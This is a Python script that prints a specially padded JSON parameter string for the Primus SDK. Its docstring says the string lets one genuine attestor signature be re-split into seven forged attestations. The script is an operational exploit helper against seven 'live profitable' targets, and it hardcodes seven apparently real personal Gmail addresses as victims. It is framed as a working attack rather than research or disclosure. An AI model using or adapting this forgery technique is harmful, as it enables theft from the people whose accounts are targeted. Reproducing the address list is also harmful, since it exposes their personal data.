#!/usr/bin/env python3
"""Print the exact compact JSON additionParams string to pass to Primus SDK setAdditionParams()
for the 7 live profitable Google-account targets at EX-279 pin block 77039566.
The string is valid JSON and contains each target condition P_i with an 8-byte pad segment after it,
so one real attestor signature can be re-split into 7 forged attestations B_i (see Claim.s.sol).
Usage: python3 prepare_addition_params.py [--ids id1,id2,...] [--field '$[2]']
"""
import argparse, json, sys
DEFAULT_IDS = [
    "milad.keramatii@gmail.com",
    "kuchababla6@gmail.com",
    "firefox41122@gmail.com",
    "ashwinagarwal44@gmail.com",
    "yandex41122@gmail.com",
    "phamdieuan4886@gmail.com",
    "pronoychakm7@gmail.com",
]
KEYS = ["bbbb", "cccc", "dddd", "eeee", "ffff", "gggg", "hhhh", "iiii", "jjjj", "kkkk"]

def build(ids, field="$.email"):
    if not ids:
        raise SystemExit("need at least one target id")
    if len(ids) - 1 > len(KEYS):
        raise SystemExit("too many targets for 8-byte JSON pad keys")
    parts = ['{"a":']
    for i, ident in enumerate(ids):
        p = '{"op":"STREQ","field":"' + field + '","value":' + json.dumps(ident, separators=(",", ":")) + "}"
        if i > 0:
            # 8 bytes exactly: ,"bbbb": => 1+1+4+1+1 = 8
            parts.append(',"' + KEYS[i - 1] + '":')
        parts.append(p)
    parts.append(',"zz":"y"}')
    out = "".join(parts)
    json.loads(out)  # must be valid JSON
    return out

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--ids", default=",".join(DEFAULT_IDS))
    ap.add_argument("--field", default="$.email")
    args = ap.parse_args()
    print(build([x for x in args.ids.split(",") if x], args.field))
